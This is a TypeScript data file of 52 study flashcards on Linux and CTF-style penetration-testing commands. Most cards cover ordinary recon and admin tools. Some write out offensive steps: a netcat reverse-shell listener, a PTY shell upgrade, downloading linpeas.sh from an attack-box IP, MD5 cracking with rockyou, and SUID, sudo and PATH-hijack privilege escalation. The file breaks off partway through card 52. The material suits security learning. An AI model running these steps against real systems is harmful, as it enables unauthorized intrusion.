export type FlashcardCategory =
  | 'Linux Navigation'
  | 'Pipes & Filtering'
  | 'Permissions & Users'
  | 'Networking & Recon'
  | 'Web & Shells'
  | 'PrivEsc & Defense';

export interface FlashcardPartBreakdown {
  part: string;
  meaningSimple: string;
}

export interface CommandFlashcard {
  id: string;
  number: number;
  category: FlashcardCategory;
  frontGoal: string;
  exactCommand: string;
  flagBreakdown: FlashcardPartBreakdown[];
  cyberLinuxConnection: string;
}

export const FLASHCARD_CATEGORIES: FlashcardCategory[] = [
  'Linux Navigation',
  'Pipes & Filtering',
  'Permissions & Users',
  'Networking & Recon',
  'Web & Shells',
  'PrivEsc & Defense'
];

export const COMMAND_FLASHCARDS: CommandFlashcard[] = [
  // =========================================================================
  // CATEGORY 1: LINUX NAVIGATION (CARDS 1–9)
  // =========================================================================
  {
    id: 'fc-1',
    number: 1,
    category: 'Linux Navigation',
    frontGoal: 'Print the full path of the folder you are currently standing inside.',
    exactCommand: 'pwd',
    flagBreakdown: [
      {
        part: 'pwd',
        meaningSimple: 'Print Working Directory — displays your exact folder path starting from root (/).'
      }
    ],
    cyberLinuxConnection:
      'After catching a reverse shell, running pwd is your very first move so you know where you landed on the server.'
  },
  {
    id: 'fc-2',
    number: 2,
    category: 'Linux Navigation',
    frontGoal: 'Show all files in the current directory, including hidden dot-files, with full permissions and file sizes.',
    exactCommand: 'ls -la',
    flagBreakdown: [
      { part: 'ls', meaningSimple: 'List directory contents.' },
      { part: '-l', meaningSimple: 'Long format: shows permissions, owner, group, size, and date.' },
      { part: '-a', meaningSimple: 'All files: reveals hidden files starting with a dot (like .env or .bash_history).' }
    ],
    cyberLinuxConnection:
      'Normal ls hides dot-files; ls -la uncovers leaked .env credentials, .ssh keys, and command histories.'
  },
  {
    id: 'fc-3',
    number: 3,
    category: 'Linux Navigation',
    frontGoal: 'Move up one folder level to the parent directory.',
    exactCommand: 'cd ..',
    flagBreakdown: [
      { part: 'cd', meaningSimple: 'Change Directory.' },
      { part: '..', meaningSimple: 'Shorthand for the parent folder directly above your current folder.' }
    ],
    cyberLinuxConnection:
      'Understanding .. is also the foundation of Directory Traversal attacks (../../etc/passwd) in web security.'
  },
  {
    id: 'fc-4',
    number: 4,
    category: 'Linux Navigation',
    frontGoal: 'Print the entire text of a short file (such as a flag or note) directly into the terminal.',
    exactCommand: 'cat flag.txt',
    flagBreakdown: [
      { part: 'cat', meaningSimple: 'Concatenate & print file contents to your screen.' },
      { part: 'flag.txt', meaningSimple: 'The target file you want to read.' }
    ],
    cyberLinuxConnection:
      'Used in every CTF to read captured user.txt/root.txt flags, config files, and source code.'
  },
  {
    id: 'fc-5',
    number: 5,
    category: 'Linux Navigation',
    frontGoal: 'Read only the first 20 lines of a large file without flooding your terminal screen.',
    exactCommand: 'head -n 20 /var/log/syslog',
    flagBreakdown: [
      { part: 'head', meaningSimple: 'Display the top (beginning) of a file.' },
      { part: '-n 20', meaningSimple: 'Limit output to the first 20 lines.' },
      { part: '/var/log/syslog', meaningSimple: 'Path to the system log file.' }
    ],
    cyberLinuxConnection:
      'Lets you quickly inspect the structure of huge wordlists or log files before running heavy searches.'
  },
  {
    id: 'fc-6',
    number: 6,
    category: 'Linux Navigation',
    frontGoal: 'Watch new lines appear at the bottom of a log file in real time as events happen.',
    exactCommand: 'tail -f /var/log/auth.log',
    flagBreakdown: [
      { part: 'tail', meaningSimple: 'Display the bottom (most recent lines) of a file.' },
      { part: '-f', meaningSimple: 'Follow mode: keeps the file open and streams new lines live.' },
      { part: '/var/log/auth.log', meaningSimple: 'Linux authentication and login log.' }
    ],
    cyberLinuxConnection:
      'Blue team defenders watch tail -f during live incidents; red teamers use it to test if their web requests trigger log entries.'
  },
  {
    id: 'fc-7',
    number: 7,
    category: 'Linux Navigation',
    frontGoal: 'Identify what kind of file an unknown binary or extensionless file actually is.',
    exactCommand: 'file mystery_artifact',
    flagBreakdown: [
      { part: 'file', meaningSimple: 'Inspects the file header ("magic bytes") instead of trusting the filename extension.' },
      { part: 'mystery_artifact', meaningSimple: 'The unknown file you want to identify.' }
    ],
    cyberLinuxConnection:
      'CTF authors often disguise a .zip archive or ELF executable as a .jpg; file reveals its true identity immediately.'
  },
  {
    id: 'fc-8',
    number: 8,
    category: 'Linux Navigation',
    frontGoal: 'Search the entire filesystem for a file named user.txt while hiding "Permission denied" error noise.',
    exactCommand: 'find / -name "user.txt" 2>/dev/null',
    flagBreakdown: [
      { part: 'find /', meaningSimple: 'Start searching recursively from the root directory (/).' },
      { part: '-name "user.txt"', meaningSimple: 'Match files whose exact name is user.txt.' },
      { part: '2>/dev/null', meaningSimple: 'Redirect standard error (stream 2) into the black hole so permission errors disappear.' }
    ],
    cyberLinuxConnection:
      'Appending 2>/dev/null turns 500 lines of unreadable error spam into a clean 1-line path to your CTF flag.'
  },
  {
    id: 'fc-9',
    number: 9,
    category: 'Linux Navigation',
    frontGoal: 'Find the exact folder path of an installed command or binary like python3 or nmap.',
    exactCommand: 'which python3',
    flagBreakdown: [
      { part: 'which', meaningSimple: 'Searches your $PATH directories to locate where an executable lives.' },
      { part: 'python3', meaningSimple: 'The program name you are checking.' }
    ],
    cyberLinuxConnection:
      'Essential on target servers to see if Python, gcc, curl, or netcat are installed for shell upgrades.'
  },

  // =========================================================================
  // CATEGORY 2: PIPES & FILTERING (CARDS 10–18)
  // =========================================================================
  {
    id: 'fc-10',
    number: 10,
    category: 'Pipes & Filtering',
    frontGoal: 'Search inside a file for the word "password" (ignoring uppercase/lowercase) and show line numbers.',
    exactCommand: 'grep -in "password" config.php',
    flagBreakdown: [
      { part: 'grep', meaningSimple: 'Search plain-text lines matching a pattern.' },
      { part: '-i', meaningSimple: 'Case-insensitive: matches password, PASSWORD, or Password.' },
      { part: '-n', meaningSimple: 'Line numbers: prints the exact line number where the match lives.' },
      { part: '"password" config.php', meaningSimple: 'The keyword and target file.' }
    ],
    cyberLinuxConnection:
      'Quickly pinpoints hardcoded database credentials inside web application source files.'
  },
  {
    id: 'fc-11',
    number: 11,
    category: 'Pipes & Filtering',
    frontGoal: 'Search recursively through every file in /var/www for the string "DB_PASS".',
    exactCommand: 'grep -rn "DB_PASS" /var/www/',
    flagBreakdown: [
      { part: 'grep', meaningSimple: 'Search text patterns.' },
      { part: '-r', meaningSimple: 'Recursive: dives into all subfolders automatically.' },
      { part: '-n', meaningSimple: 'Prints the line number alongside each filename.' },
      { part: '"DB_PASS" /var/www/', meaningSimple: 'Search keyword and web root directory.' }
    ],
    cyberLinuxConnection:
      'Instead of opening 200 PHP files by hand, grep -rn scans an entire web app for secrets in one second.'
  },
  {
    id: 'fc-12',
    number: 12,
    category: 'Pipes & Filtering',
    frontGoal: 'Filter a log file by hiding noisy normal lines that contain the word "INFO".',
    exactCommand: 'grep -v "INFO" app.log',
    flagBreakdown: [
      { part: 'grep', meaningSimple: 'Pattern search utility.' },
      { part: '-v', meaningSimple: 'Invert match: shows only lines that DO NOT contain the pattern.' },
      { part: '"INFO" app.log', meaningSimple: 'The word to exclude and the log file.' }
    ],
    cyberLinuxConnection:
      'Strips away thousands of routine log messages so rare ERROR or attack lines stand out clearly.'
  },
  {
    id: 'fc-13',
    number: 13,
    category: 'Pipes & Filtering',
    frontGoal: 'Count how many total lines exist in the output of a filtered log search.',
    exactCommand: 'grep "Failed password" /var/log/auth.log | wc -l',
    flagBreakdown: [
      { part: 'grep "Failed password" /var/log/auth.log', meaningSimple: 'Find all failed SSH login lines.' },
      { part: '|', meaningSimple: 'Pipe: sends the output of grep directly into the next command.' },
      { part: 'wc -l', meaningSimple: 'Word Count (Lines mode): counts total newline characters.' }
    ],
    cyberLinuxConnection:
      'Instantly tells a defender whether a server experienced 3 typos or a 5,000-attempt brute-force attack.'
  },
  {
    id: 'fc-14',
    number: 14,
    category: 'Pipes & Filtering',
    frontGoal: 'Extract only the first column (username) from /etc/passwd where fields are separated by colons (:).',
    exactCommand: 'cut -d ":" -f 1 /etc/passwd',
    flagBreakdown: [
      { part: 'cut', meaningSimple: 'Slices columns out of structured text lines.' },
      { part: '-d ":"', meaningSimple: 'Delimiter: split columns wherever a colon (:) appears.' },
      { part: '-f 1', meaningSimple: 'Field 1: keep only the first column.' },
      { part: '/etc/passwd', meaningSimple: 'System user account file.' }
    ],
    cyberLinuxConnection:
      'Gives you a clean list of every valid username on a Linux box for enumeration or auditing.'
  },
  {
    id: 'fc-15',
    number: 15,
    category: 'Pipes & Filtering',
    frontGoal: 'Print only the first column (client IP addresses) from a space-separated web access.log.',
    exactCommand: "awk '{print $1}' access.log",
    flagBreakdown: [
      { part: 'awk', meaningSimple: 'Column-aware text processing tool (splits on whitespace by default).' },
      { part: "'{print $1}'", meaningSimple: 'Print column #1 of every line.' },
      { part: 'access.log', meaningSimple: 'Web server access log file.' }
    ],
    cyberLinuxConnection:
      'Pulls every visitor IP out of an Apache or Nginx log so you can spot top scanners and attackers.'
  },
  {
    id: 'fc-16',
    number: 16,
    category: 'Pipes & Filtering',
    frontGoal: 'Count and rank unique IP addresses from most frequent to least frequent.',
    exactCommand: "awk '{print $1}' access.log | sort | uniq -c | sort -nr",
    flagBreakdown: [
      { part: 'sort', meaningSimple: 'Groups identical lines together alphabetically.' },
      { part: 'uniq -c', meaningSimple: 'Collapses duplicates and prefixes each with its occurrence count.' },
      { part: 'sort -nr', meaningSimple: 'Sort Numerically (-n) in Reverse (-r) so highest counts appear on top.' }
    ],
    cyberLinuxConnection:
      'The classic Blue Team pipeline for uncovering which IP address is hammering a web server or login page.'
  },
  {
    id: 'fc-17',
    number: 17,
    category: 'Pipes & Filtering',
    frontGoal: 'Extract readable ASCII text strings hidden inside a compiled binary program.',
    exactCommand: 'strings mystery_bin | grep -i "flag"',
    flagBreakdown: [
      { part: 'strings', meaningSimple: 'Scans a binary file and prints sequences of 4+ printable characters.' },
      { part: '| grep -i "flag"', meaningSimple: 'Filters those extracted strings for the word "flag".' }
    ],
    cyberLinuxConnection:
      'Often solves beginner reverse-engineering challenges in seconds by pulling hardcoded passwords straight out of binaries.'
  },
  {
    id: 'fc-18',
    number: 18,
    category: 'Pipes & Filtering',
    frontGoal: 'Decode a Base64-encoded string back into readable plain text inside the terminal.',
    exactCommand: 'echo "ZmxhZ3tsMW51eF9wMXBlc30=" | base64 -d',
    flagBreakdown: [
      { part: 'echo "..."', meaningSimple: 'Outputs the encoded text string.' },
      { part: '|', meaningSimple: 'Pipes that text into the base64 command.' },
      { part: 'base64 -d', meaningSimple: 'Decode mode (-d): converts Base64 back into original bytes/text.' }
    ],
    cyberLinuxConnection:
      'Web cookies, tokens, and CTF hints are frequently Base64-encoded (often ending in = or ==).'
  },

  // =========================================================================
  // CATEGORY 3: PERMISSIONS & USERS (CARDS 19–27)
  // =========================================================================
  {
    id: 'fc-19',
    number: 19,
    category: 'Permissions & Users',
    frontGoal: 'Print the current username and all security groups your account belongs to.',
    exactCommand: 'id',
    flagBreakdown: [
      {
        part: 'id',
        meaningSimple: 'Displays your UID (User ID), GID (Group ID), and supplementary group memberships.'
      }
    ],
    cyberLinuxConnection:
      'Membership in special groups like docker, lxd, adm, or sudo can grant instant privilege escalation paths.'
  },
  {
    id: 'fc-20',
    number: 20,
    category: 'Permissions & Users',
    frontGoal: 'Make a downloaded Bash script executable so you can run it with ./script.sh.',
    exactCommand: 'chmod +x script.sh',
    flagBreakdown: [
      { part: 'chmod', meaningSimple: 'Change Mode (modify file permissions).' },
      { part: '+x', meaningSimple: 'Add the execute (x) permission bit.' },
      { part: 'script.sh', meaningSimple: 'The target script file.' }
    ],
    cyberLinuxConnection:
      'When you transfer an enumeration tool like linpeas.sh to a target box, you must chmod +x it before running.'
  },
  {
    id: 'fc-21',
    number: 21,
    category: 'Permissions & Users',
    frontGoal: 'Lock down an SSH private key so ONLY the file owner can read and write it (mode 600).',
    exactCommand: 'chmod 600 id_rsa',
    flagBreakdown: [
      { part: 'chmod', meaningSimple: 'Change file permissions.' },
      { part: '600', meaningSimple: 'Owner = Read+Write (4+2=6), Group = None (0), Others = None (0).' },
      { part: 'id_rsa', meaningSimple: 'Your private SSH key file.' }
    ],
    cyberLinuxConnection:
      'OpenSSH refuses to use a stolen or copied id_rsa key if its permissions are too open ("UNPROTECTED PRIVATE KEY FILE").'
  },
  {
    id: 'fc-22',
    number: 22,
    category: 'Permissions & Users',
    frontGoal: 'Change both the user owner and group owner of a file to www-data.',
    exactCommand: 'chown www-data:www-data config.php',
    flagBreakdown: [
      { part: 'chown', meaningSimple: 'Change Owner.' },
      { part: 'www-data:www-data', meaningSimple: 'New user owner : new group owner (separated by colon).' },
      { part: 'config.php', meaningSimple: 'Target file.' }
    ],
    cyberLinuxConnection:
      'Sysadmins use chown to ensure web files are owned properly without granting dangerous 777 world-writable access.'
  },
  {
    id: 'fc-23',
    number: 23,
    category: 'Permissions & Users',
    frontGoal: 'Check which commands your current user is allowed to run as root via sudo.',
    exactCommand: 'sudo -l',
    flagBreakdown: [
      { part: 'sudo', meaningSimple: 'Superuser Do (execute commands as another user/root).' },
      { part: '-l', meaningSimple: 'List mode: prints your allowed sudo rules from /etc/sudoers.' }
    ],
    cyberLinuxConnection:
      'Always the #1 command in Linux Privilege Escalation; one NOPASSWD entry on a binary in GTFOBins often leads straight to root.'
  },
  {
    id: 'fc-24',
    number: 24,
    category: 'Permissions & Users',
    frontGoal: 'Switch to another user account (e.g., devops) with a full login environment.',
    exactCommand: 'su - devops',
    flagBreakdown: [
      { part: 'su', meaningSimple: 'Switch User.' },
      { part: '-', meaningSimple: 'Load a clean login shell with the target user’s home folder and PATH.' },
      { part: 'devops', meaningSimple: 'The target username.' }
    ],
    cyberLinuxConnection:
      'Used for lateral movement once you crack or discover another user’s password on the same machine.'
  },
  {
    id: 'fc-25',
    number: 25,
    category: 'Permissions & Users',
    frontGoal: 'List only real human/service accounts in /etc/passwd that have an interactive bash shell.',
    exactCommand: 'grep "/bin/bash" /etc/passwd',
    flagBreakdown: [
      { part: 'grep "/bin/bash"', meaningSimple: 'Filter for lines ending with the /bin/bash login shell.' },
      { part: '/etc/passwd', meaningSimple: 'World-readable file listing all user accounts on Linux.' }
    ],
    cyberLinuxConnection:
      'Filters out 30+ non-login system daemons (/usr/sbin/nologin) so you immediately see which accounts can log in via SSH.'
  },
  {
    id: 'fc-26',
    number: 26,
    category: 'Permissions & Users',
    frontGoal: 'Find all SUID binaries on the system that execute with their file owner’s (often root) privileges.',
    exactCommand: 'find / -perm -u=s -type f 2>/dev/null',
    flagBreakdown: [
      { part: 'find /', meaningSimple: 'Search the entire filesystem.' },
      { part: '-perm -u=s', meaningSimple: 'Match files that have the SUID (Set Owner User ID) bit set.' },
      { part: '-type f', meaningSimple: 'Match regular files only (ignore directories).' },
      { part: '2>/dev/null', meaningSimple: 'Silence permission denied errors.' }
    ],
    cyberLinuxConnection:
      'If an admin accidentally sets SUID on python, find, vim, or bash, GTFOBins shows how to spawn an instant root shell.'
  },
  {
    id: 'fc-27',
    number: 27,
    category: 'Permissions & Users',
    frontGoal: 'Generate a modern Ed25519 SSH public/private key pair for passwordless login.',
    exactCommand: 'ssh-keygen -t ed25519',
    flagBreakdown: [
      { part: 'ssh-keygen', meaningSimple: 'OpenSSH key generation utility.' },
      { part: '-t ed25519', meaningSimple: 'Specify the fast, high-security Ed25519 elliptic-curve algorithm.' }
    ],
    cyberLinuxConnection:
      'Used by defenders to replace weak SSH passwords and by testers to persist access via ~/.ssh/authorized_keys.'
  },

  // =========================================================================
  // CATEGORY 4: NETWORKING & RECON (CARDS 28–36)
  // =========================================================================
  {
    id: 'fc-28',
    number: 28,
    category: 'Networking & Recon',
    frontGoal: 'Display all network interfaces and IP addresses assigned to your Linux machine.',
    exactCommand: 'ip a',
    flagBreakdown: [
      { part: 'ip', meaningSimple: 'Modern Linux network configuration tool.' },
      { part: 'a', meaningSimple: 'Short for "address" — shows eth0, lo, and VPN interfaces like tun0.' }
    ],
    cyberLinuxConnection:
      'Before creating a reverse shell payload, always check ip a for your tun0 VPN IP address.'
  },
  {
    id: 'fc-29',
    number: 29,
    category: 'Networking & Recon',
    frontGoal: 'Send exactly 3 ICMP echo requests to test if a target host is reachable across the network.',
    exactCommand: 'ping -c 3 10.10.10.25',
    flagBreakdown: [
      { part: 'ping', meaningSimple: 'Sends ICMP Echo Request packets to verify connectivity.' },
      { part: '-c 3', meaningSimple: 'Count 3: stop automatically after 3 packets (Linux ping runs forever without -c).' },
      { part: '10.10.10.25', meaningSimple: 'Target IP address.' }
    ],
    cyberLinuxConnection:
      'Confirms your lab VPN connection can reach the target CTF box before starting Nmap.'
  },
  {
    id: 'fc-30',
    number: 30,
    category: 'Networking & Recon',
    frontGoal: 'List all locally listening TCP/UDP ports and the process names bound to them.',
    exactCommand: 'ss -tulnp',
    flagBreakdown: [
      { part: 'ss', meaningSimple: 'Socket Statistics (modern replacement for netstat).' },
      { part: '-t -u', meaningSimple: 'Show TCP (-t) and UDP (-u) sockets.' },
      { part: '-l -n', meaningSimple: 'Listening sockets only (-l) with numeric port numbers (-n).' },
      { part: '-p', meaningSimple: 'Show the process name and PID owning each port.' }
    ],
    cyberLinuxConnection:
      'Reveals internal-only services listening on 127.0.0.1 (like internal databases or admin panels) that external Nmap scans cannot see.'
  },
  {
    id: 'fc-31',
    number: 31,
    category: 'Networking & Recon',
    frontGoal: 'Scan a target IP to detect exact service versions and run default safe Nmap recon scripts.',
    exactCommand: 'nmap -sC -sV 10.10.10.25',
    flagBreakdown: [
      { part: 'nmap', meaningSimple: 'Network Mapper port scanner.' },
      { part: '-sC', meaningSimple: 'Run default NSE recon scripts (checks anonymous FTP, HTTP titles, SSH keys).' },
      { part: '-sV', meaningSimple: 'Probe open ports to identify exact software names and version numbers.' },
      { part: '10.10.10.25', meaningSimple: 'Target IP address.' }
    ],
    cyberLinuxConnection:
      'The bread-and-butter initial CTF scan that maps every open door and software version on a target.'
  },
  {
    id: 'fc-32',
    number: 32,
    category: 'Networking & Recon',
    frontGoal: 'Scan all 65,535 TCP ports on a target instead of only the default top 1,000 ports.',
    exactCommand: 'nmap -p- 10.10.10.25',
    flagBreakdown: [
      { part: 'nmap', meaningSimple: 'Network Mapper.' },
      { part: '-p-', meaningSimple: 'Shorthand for -p 1-65535 (every possible TCP port).' },
      { part: '10.10.10.25', meaningSimple: 'Target IP address.' }
    ],
    cyberLinuxConnection:
      'When the default 1,000-port scan looks empty, -p- uncovers hidden web servers or SSH ports living on high ports like 8080 or 2222.'
  },
  {
    id: 'fc-33',
    number: 33,
    category: 'Networking & Recon',
    frontGoal: 'Scan a target that blocks ICMP ping requests by telling Nmap to skip the host discovery check.',
    exactCommand: 'nmap -Pn -sV 10.10.10.25',
    flagBreakdown: [
      { part: 'nmap', meaningSimple: 'Network Mapper.' },
      { part: '-Pn', meaningSimple: 'Treat host as online (No Ping) and proceed straight to port scanning.' },
      { part: '-sV 10.10.10.25', meaningSimple: 'Detect service versions on the target.' }
    ],
    cyberLinuxConnection:
      'Windows hosts and firewalled servers often drop ICMP pings; -Pn prevents Nmap from quitting early.'
  },
  {
    id: 'fc-34',
    number: 34,
    category: 'Networking & Recon',
    frontGoal: 'Query DNS records for a domain and return only the short IP answer.',
    exactCommand: 'dig +short example.com',
    flagBreakdown: [
      { part: 'dig', meaningSimple: 'Domain Information Groper (DNS lookup tool).' },
      { part: '+short', meaningSimple: 'Output only the clean IP address or record value without verbose headers.' },
      { part: 'example.com', meaningSimple: 'Target domain name.' }
    ],
    cyberLinuxConnection:
      'Quickly resolves domain names, TXT records, and subdomains during passive and active recon.'
  },
  {
    id: 'fc-35',
    number: 35,
    category: 'Networking & Recon',
    frontGoal: 'Connect via SSH to a server running on a non-standard port (2222) using a private key file.',
    exactCommand: 'ssh -i id_rsa -p 2222 maya@10.10.10.25',
    flagBreakdown: [
      { part: 'ssh', meaningSimple: 'Secure Shell remote login client.' },
      { part: '-i id_rsa', meaningSimple: 'Identity file: authenticate using the private key id_rsa.' },
      { part: '-p 2222', meaningSimple: 'Connect to custom TCP port 2222 instead of default port 22.' },
      { part: 'maya@10.10.10.25', meaningSimple: 'Username @ target IP.' }
    ],
    cyberLinuxConnection:
      'Turns a leaked private key discovered during web enumeration into an interactive Linux foothold.'
  },
  {
    id: 'fc-36',
    number: 36,
    category: 'Networking & Recon',
    frontGoal: 'Check which firewall rules are active on an Ubuntu/Debian server.',
    exactCommand: 'sudo ufw status numbered',
    flagBreakdown: [
      { part: 'sudo ufw', meaningSimple: 'Uncomplicated Firewall management utility.' },
      { part: 'status numbered', meaningSimple: 'List active allow/deny rules with rule numbers.' }
    ],
    cyberLinuxConnection:
      'Shows sysadmins which ports are exposed to the public and helps blue teamers verify network segmentation.'
  },

  // =========================================================================
  // CATEGORY 5: WEB & SHELLS (CARDS 37–45)
  // =========================================================================
  {
    id: 'fc-37',
    number: 37,
    category: 'Web & Shells',
    frontGoal: 'Fetch a web page along with its HTTP response headers (Status code, Server banner, Set-Cookie).',
    exactCommand: 'curl -i http://10.10.10.25',
    flagBreakdown: [
      { part: 'curl', meaningSimple: 'Command-line HTTP client.' },
      { part: '-i', meaningSimple: 'Include HTTP response headers above the HTML body.' },
      { part: 'http://10.10.10.25', meaningSimple: 'Target URL.' }
    ],
    cyberLinuxConnection:
      'Reveals hidden server headers (like X-Powered-By, Server versions, and custom cookies) that a browser address bar hides.'
  },
  {
    id: 'fc-38',
    number: 38,
    category: 'Web & Shells',
    frontGoal: 'Fetch ONLY the HTTP response headers of a web server without downloading the body.',
    exactCommand: 'curl -I http://10.10.10.25',
    flagBreakdown: [
      { part: 'curl', meaningSimple: 'Command-line HTTP client.' },
      { part: '-I', meaningSimple: 'Sends an HTTP HEAD request and prints only the response headers.' },
      { part: 'http://10.10.10.25', meaningSimple: 'Target URL.' }
    ],
    cyberLinuxConnection:
      'Fastest way to fingerprint a web server’s status code, redirect location, and backend framework.'
  },
  {
    id: 'fc-39',
    number: 39,
    category: 'Web & Shells',
    frontGoal: 'Brute-force hidden directories and .php/.txt files on a web server using a wordlist.',
    exactCommand: 'gobuster dir -u http://10.10.10.25 -w common.txt -x php,txt',
    flagBreakdown: [
      { part: 'gobuster dir', meaningSimple: 'Run Gobuster in Directory/File enumeration mode.' },
      { part: '-u http://10.10.10.25', meaningSimple: 'Target base URL.' },
      { part: '-w common.txt', meaningSimple: 'Path to the dictionary wordlist.' },
      { part: '-x php,txt', meaningSimple: 'Also test file extensions (.php and .txt) for every word.' }
    ],
    cyberLinuxConnection:
      'Uncovers unlinked admin panels (/admin.php) and leftover backup notes (/todo.txt) that web crawlers miss.'
  },
  {
    id: 'fc-40',
    number: 40,
    category: 'Web & Shells',
    frontGoal: 'Open a Netcat listener on local TCP port 4444 to catch an incoming reverse shell.',
    exactCommand: 'nc -lvnp 4444',
    flagBreakdown: [
      { part: 'nc', meaningSimple: 'Netcat — the TCP/UDP networking Swiss-army knife.' },
      { part: '-l', meaningSimple: 'Listen mode: wait for an incoming connection instead of initiating one.' },
      { part: '-v -n', meaningSimple: 'Verbose output (-v) and numeric IPs only (-n, skip slow DNS lookups).' },
      { part: '-p 4444', meaningSimple: 'Local port number to listen on.' }
    ],
    cyberLinuxConnection:
      'Because firewalls usually block incoming bind shells, opening an nc listener on your attack box lets the target connect outward to you.'
  },
  {
    id: 'fc-41',
    number: 41,
    category: 'Web & Shells',
    frontGoal: 'Upgrade a fragile "dumb" reverse shell into an interactive pseudo-terminal (PTY) using Python.',
    exactCommand: 'python3 -c \'import pty; pty.spawn("/bin/bash")\'',
    flagBreakdown: [
      { part: 'python3 -c', meaningSimple: 'Run a 1-line Python command string directly from the terminal.' },
      { part: 'import pty;', meaningSimple: 'Load Python’s built-in pseudo-terminal library.' },
      { part: 'pty.spawn("/bin/bash")', meaningSimple: 'Wrap /bin/bash inside a real terminal device.' }
    ],
    cyberLinuxConnection:
      'Dumb netcat shells break when you run su, sudo, or ssh; spawning a PTY makes interactive prompts work cleanly.'
  },
  {
    id: 'fc-42',
    number: 42,
    category: 'Web & Shells',
    frontGoal: 'Spin up a temporary HTTP web server on port 8000 in your current folder to transfer files.',
    exactCommand: 'python3 -m http.server 8000',
    flagBreakdown: [
      { part: 'python3 -m http.server', meaningSimple: 'Launch Python’s built-in HTTP file server module.' },
      { part: '8000', meaningSimple: 'Listen on TCP port 8000 (serves files from your current pwd).' }
    ],
    cyberLinuxConnection:
      'Lets your attack box host tools like linpeas.sh so the target server can download them with wget or curl.'
  },
  {
    id: 'fc-43',
    number: 43,
    category: 'Web & Shells',
    frontGoal: 'Download a script from your attack box into the target server’s world-writable /tmp directory.',
    exactCommand: 'wget http://10.10.14.5:8000/linpeas.sh -O /tmp/linpeas.sh',
    flagBreakdown: [
      { part: 'wget http://...', meaningSimple: 'Download a file over HTTP.' },
      { part: '-O /tmp/linpeas.sh', meaningSimple: 'Output file: save the downloaded file explicitly into /tmp/linpeas.sh.' }
    ],
    cyberLinuxConnection:
      'Web service users like www-data usually cannot write to /var/www, so /tmp or /dev/shm is your safe staging folder.'
  },
  {
    id: 'fc-44',
    number: 44,
    category: 'Web & Shells',
    frontGoal: 'Crack a raw MD5 password hash offline using John the Ripper and the rockyou.txt wordlist.',
    exactCommand: 'john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt',
    flagBreakdown: [
      { part: 'john', meaningSimple: 'John the Ripper offline password hash cracker.' },
      { part: '--format=raw-md5', meaningSimple: 'Tell John the hash algorithm is standard 32-hex-character MD5.' },
      { part: '--wordlist=.../rockyou.txt', meaningSimple: 'Compare candidate passwords from rockyou.txt.' },
      { part: 'hash.txt', meaningSimple: 'File containing the target hash.' }
    ],
    cyberLinuxConnection:
      'Hashes are one-way math; crackers hash each word in rockyou.txt until the output matches the leaked hash.'
  },
  {
    id: 'fc-45',
    number: 45,
    category: 'Web & Shells',
    frontGoal: 'Calculate the SHA-256 cryptographic hash of a file to verify its integrity.',
    exactCommand: 'sha256sum /etc/passwd',
    flagBreakdown: [
      { part: 'sha256sum', meaningSimple: 'Computes a 256-bit (64-hex-character) SHA-256 fingerprint of a file.' },
      { part: '/etc/passwd', meaningSimple: 'The file being fingerprinted.' }
    ],
    cyberLinuxConnection:
      'File Integrity Monitors compare sha256sum fingerprints over time to detect if an attacker modified critical system files.'
  },

  // =========================================================================
  // CATEGORY 6: PRIVESC & DEFENSE (CARDS 46–54)
  // =========================================================================
  {
    id: 'fc-46',
    number: 46,
    category: 'PrivEsc & Defense',
    frontGoal: 'Inspect all system-wide scheduled cron tasks to see if root runs any writable scripts.',
    exactCommand: 'cat /etc/crontab',
    flagBreakdown: [
      { part: 'cat', meaningSimple: 'Print file contents.' },
      { part: '/etc/crontab', meaningSimple: 'System-wide cron schedule table showing timing, user (often root), and command path.' }
    ],
    cyberLinuxConnection:
      'If root runs a scheduled script every minute and that script has weak write permissions, any user can edit it to escalate privileges.'
  },
  {
    id: 'fc-47',
    number: 47,
    category: 'PrivEsc & Defense',
    frontGoal: 'List all currently running processes across all users on the Linux machine.',
    exactCommand: 'ps aux',
    flagBreakdown: [
      { part: 'ps', meaningSimple: 'Process Status snapshot.' },
      { part: 'a', meaningSimple: 'Show processes for all users, not just yourself.' },
      { part: 'u', meaningSimple: 'Include the user/owner column and CPU/memory stats.' },
      { part: 'x', meaningSimple: 'Include background daemons not attached to a terminal.' }
    ],
    cyberLinuxConnection:
      'Helps both attackers and defenders spot background scripts, database services, or suspicious reverse shells running under root or www-data.'
  },
  {
    id: 'fc-48',
    number: 48,
    category: 'PrivEsc & Defense',
    frontGoal: 'Print the $PATH environment variable to see the order of folders Linux searches for commands.',
    exactCommand: 'echo $PATH',
    flagBreakdown: [
      { part: 'echo', meaningSimple: 'Print text or variable value.' },
      { part: '$PATH', meaningSimple: 'Colon-separated list of directories searched whenever you type a relative command name.' }
    ],
    cyberLinuxConnection:
      'If a privileged SUID program calls a command like "tar" without its full /bin/tar path, prepending /tmp to $PATH enables PATH hijacking.'
  },
  {
    id: 'fc-49',
    number: 49,
    category: 'PrivEsc & Defense',
    frontGoal: 'Find all files owned by your current user (or group) across the filesystem.',
    exactCommand: 'find / -user $(whoami) 2>/dev/null | grep -v "/proc"',
    flagBreakdown: [
      { part: 'find / -user $(whoami)', meaningSimple: 'Find files owned by your current username.' },
      { part: '2>/dev/null', meaningSimple: 'Hide permission errors.' },
      { part: '| grep -v "/proc"', meaningSimple: 'Exclude noisy virtual /proc process files.' }
    ],
    cyberLinuxConnection:
      'Quickly reveals custom scripts, backup notes, or hidden folders created specifically for your account outside /home.'
  },
  {
    id: 'fc-50',
    number: 50,
    category: 'PrivEsc & Defense',
    frontGoal: 'Display the Linux kernel version and system architecture (64-bit vs 32-bit).',
    exactCommand: 'uname -a',
    flagBreakdown: [
      { part: 'uname', meaningSimple: 'Unix Name system information utility.' },
      { part: '-a', meaningSimple: 'All info: prints kernel release, hostname, build date, and CPU architecture.' }
    ],
    cyberLinuxConnection:
      'Identifies outdated Linux kernels (like DirtyPipe or DirtyCow) that need security patching.'
  },
  {
    id: 'fc-51',
    number: 51,
    category: 'PrivEsc & Defense',
    frontGoal: 'Check whether a critical Linux background service (like ssh or nginx) is active and healthy.',
    exactCommand: 'systemctl status ssh',
    flagBreakdown: [
      { part: 'systemctl', meaningSimple: 'Control utility for the systemd service manager.' },
      { part: 'status ssh', meaningSimple: 'Display active/inactive state, PID, and recent log lines for the SSH daemon.' }
    ],
    cyberLinuxConnection:
      'Sysadmins and incident responders use systemctl status to verify service health and spot unexpected daemon restarts.'
  },
  {
    id: 'fc-52',
    number: 52,
    category: 'PrivEsc & Defense',
    frontGoal: 'Extract a compressed .tar.gz backup archive found in /var/backups.',
    exactCommand: 'tar -xzvf backup.tar.gz',
